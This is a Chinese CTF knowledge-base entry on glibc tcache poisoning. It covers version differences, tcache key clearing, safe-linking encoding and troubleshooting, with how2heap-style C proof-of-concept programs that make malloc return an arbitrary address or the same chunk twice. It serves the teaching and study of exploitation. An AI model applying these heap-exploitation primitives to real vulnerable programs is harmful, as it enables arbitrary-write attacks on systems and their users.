---
id: glibc-tcache-poisoning
title: "glibc tcache poisoning：版本差异、key 绕过与 safe-linking 后写法"
category: 02-Pwn
subcategory: heap
summary: "通过 tcache next 投毒使 malloc 返回任意地址，含 2.27–2.35 差异。"
glibc_versions: [">=2.26", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [uaf, oob-write, double-free]
provides: [arbitrary-alloc, arbitrary-write]
mitigations_bypass: [tcache-key, safe-linking]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.27, glibc-2.29, glibc-2.32, tcache-poisoning, tcache_key, tcache-key, safe-linking, double-free, uaf, heap-leak]
sources:
  - "F:/aikb/kb/core/pwn/glibc/heap/tcache-poisoning.md"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.27/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.31/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.32/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.39/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/libc-heap/tcache-bin-attack.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| glibc 区间 | `tcache_entry` | 取块/释放判据 | 利用变化 |
|---|---|---|---|
| 2.26–2.28 | 只有 `next`（第二字未作 key） | 2.26 引入 tcache；Ubuntu 2.27 默认开启；`free` 未满 7 直接入缓存 | 单次 UAF 改 `next` 即裸地址投毒；2.29 前的 `tcache_dup` 可直接 double-free |
| 2.29–2.31 | `next` + `key`；`key` 等于 `tcache` 元数据指针 | 2.29 起先查 `e->key == tcache`，命中则遍历链表查重；取块需要 count > 0 | 纯 double-free 被拦；投毒前要有额外 count；可把 key 清 0 绕过相等检查 |
| 2.32–2.33 | 同上；`next` 变为 safe-linking 编码 | 返回 tcache 块时检查 16 字节对齐；`next = target ^ (pos>>12)` | 需要 heap leak（或同页逆推/元数据/重复保护）；`key` 仍为 tcache 指针，House of Io 到 2.33 可用 |
| 2.34–2.35 | 第二字仍是 `key`，但不再是 tcache 元数据指针（House of Io 在 2.34 目录消失） | safe-linking 和对齐检查继续；旧 malloc hooks 退出默认 API | 不能靠读 key 获得 tcache 基址；终点转向 FSOP/exit/TLS/应用指针 |
| 2.37–2.39 | 本地 how2heap 未再对 `tcache_poisoning.c` 分叉 | 2.32+ 规则继续；2.39 本地仍使用同一投毒 PoC | 不要把 2.32 的裸指针写法带进来；按精确 libc 处理终点 |

**结构体与魔数（x86_64）**

- `tcache_entry` 在 2.29+：`next` 在用户区 +0x00，`key` 在 +0x08；两次分配时取的是用户指针本身，不是 chunk header。
- tc_idx：`((chunksize - 0x20) + 0xf) / 0x10`；默认 64 档，chunk 0x20..0x410，每档最多 7 个，最大用户请求 0x408。
- 典型报错：`free(): double free detected in tcache 2`（key 命中）；`malloc(): unaligned tcache chunk detected`（2.32+ 且 head 未 16 字节对齐）；`malloc(): memory corruption`/段错误（链上地址不可读）。
- 2.32+ 的 `pos` 是 `&e->next`，即 tcache 中该 chunk 的用户指针地址；写成 chunk 头地址会错 0x10，XOR 结果随机化。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **写入源约束**：必须有 UAF、OOB 写或重叠写，能修改已经释放并进入 tcache 的用户的 `next`。若只能修改已分配块，先制造重叠，不要把“可以读 tcache”误当“可以改 next”。
2. **count 约束**：2.29+ 每次 `tcache_get` 先看 `counts[tc_idx] > 0` 并减一。仅一个节点时，第一次取走会把计数降为 0，下一次 malloc 不会再用被污染的 `entries`；因此通常要 `free(a); free(b)` 后投毒 `b->next`，保留至少一个合法计数。
3. **key 约束**：2.29–2.33 的 key 是 `tcache` 地址，2.34+ 是独立随机 `tcache_key`；如果 key 等于当前键，`free` 会遍历链表找自己。已有 UAF 写时把第二个 qword 置 0（不等于键）可跳过该分支；不想碰 key 就用 House of Botcake 让 unsorted 元数据覆盖它。清 key 后仍要满足计数上限等后续检查。
4. **safe-linking 约束**：2.32+ 必须写 `next_stored = target ^ (pos >> 12)`；若目标是栈/bss，需要先知道 `pos` 所在堆页。目标必须是 16 字节对齐、可读，并且最终写入时是可写页。`tcache_get` 会读取目标首字作为下一跳；若 `counts` 已降为 0，后续不会再使用这个结果。
5. **终点约束**：`tcache_get` 不检查目标的 chunk header 或大小，只按 tc_idx 取链；这便于把目标放在栈/bss，但后续 `free`/`malloc` 若再次使用它，仍需伪造合法 size 等元数据。2.34+ 不要默认 `__free_hook` 可用；先 `readelf -Ws` 确认，再考虑 `_IO_FILE_plus`、exit funcs 等。
6. **同页特例**：若 tcache 字段地址与目标指针在同一页，可不知道完整 heap 地址，用“同页逆推”恢复目标指针；跨页时必须有页号差或泄漏，具体见 safe-linking 专篇。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```c
/* tcache_poison_226_231.c: 适用于 2.26–2.31（无 safe-linking）；编译加 -std=c11 -g */
#include <assert.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
int main(void) {
    setbuf(stdout, NULL);
    _Alignas(16) size_t target = 0;          /* 必须 16 字节对齐、可写 */
    void *a = malloc(0x80);                   /* chunk 0x90, tc_idx 7 */
    void *b = malloc(0x80);
    free(a); free(b);                         /* tcache: b -> a */
    *(void **)b = (void *)&target;            /* 2.32+ 这里必须改为编码值 */
    malloc(0x80);                             /* 取走 b，留着 target 作为新 head */
    assert(malloc(0x80) == (void *)&target);  /* 取走 target */
    puts("tcache poisoning ok");
}
```

```c
/* tcache_poison_232plus.c: 适用于 2.32–2.39；confirm 目标 libc 与 key 语义 */
#include <assert.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
int main(void) {
    setbuf(stdout, NULL);
    _Alignas(16) size_t target = 0;
    void *a = malloc(0x80), *b = malloc(0x80);
    free(a); free(b);
    uintptr_t pos = (uintptr_t)b;             /* &b->next == b */
    *(uintptr_t *)b = (uintptr_t)&target ^ (pos >> 12);
    malloc(0x80);
    assert(malloc(0x80) == (void *)&target);
    puts("safe-linked tcache poisoning ok");
}
```

```c
/* 2.29+ 纯 double-free 的 key 处理：要求 free 后仍能 UAF 写 victim。 */
#include <assert.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
int main(void) {
    setbuf(stdout, NULL);
    void *v = malloc(0x80);
    free(v);
    *(volatile uintptr_t *)((char *)v + 8) = 0;   /* 清 key，避开 key==tcache/tcache_key 分支 */
    free(v);                                      /* 再次进入同一 tcache bin */
    assert(malloc(0x80) == v);
    assert(malloc(0x80) == v);                    /* 同一地址被返回两次 */
    puts("key-cleared tcache dup ok");
    return 0;
}
```

```bash
# 无调试符号时检查是否有 2.32+/2.34+ 的典型门槛与 hook 符号
LIBC=./libc.so.6
strings -a "$LIBC" | grep -E 'unaligned tcache chunk detected|double free detected in tcache 2'
readelf -Ws "$LIBC" | grep -E '__malloc_hook|__free_hook' || true
# 本地对照：关闭 tcache，观察 fastbin/unsorted 路径（仅影响本进程环境）
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./tcache_poison_232plus
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

1. **2.32+ 写裸指针**：症状是下一跳不可读/未对齐，或 `malloc(): unaligned tcache chunk detected`。把写入改成 `target ^ (pos >> 12)`，并用 GDB 确认 `pos` 是 `b` 用户区首地址而不是 `b-0x10`。
2. **2.29+ 单节点投毒**：第一次 malloc 后 `counts` 变 0，第二次直接去了别的路径，拿不到 target。先释放两个同档 chunk，投毒后仍留 1 个计数；或同时改 counts（需元数据写）。
3. **直接 double-free 被 key 拦**：出现 `free(): double free detected in tcache 2`。在允许的 UAF 前提下把第二字清零，或改建 Botcake 重叠；清 key 后确认没有破坏同一块后续要用的 `next`。
4. **目标未对齐或不可写**：2.32+ 报 unaligned；不可写页在写 payload 时 SIGSEGV。将目标按 16 字节对齐，并用 `gdb`/`vmmap` 确认权限；栈目标要选编译器实际放置的地址。
5. **2.34+ 沿用旧终点**：hook 符号不存在或没有调用路径。先检查 libc 导出符号，再切到 FSOP、exit funcs、TLS 或程序自定义回调；仍需保持本机的 tcache/safe-linking 约束。
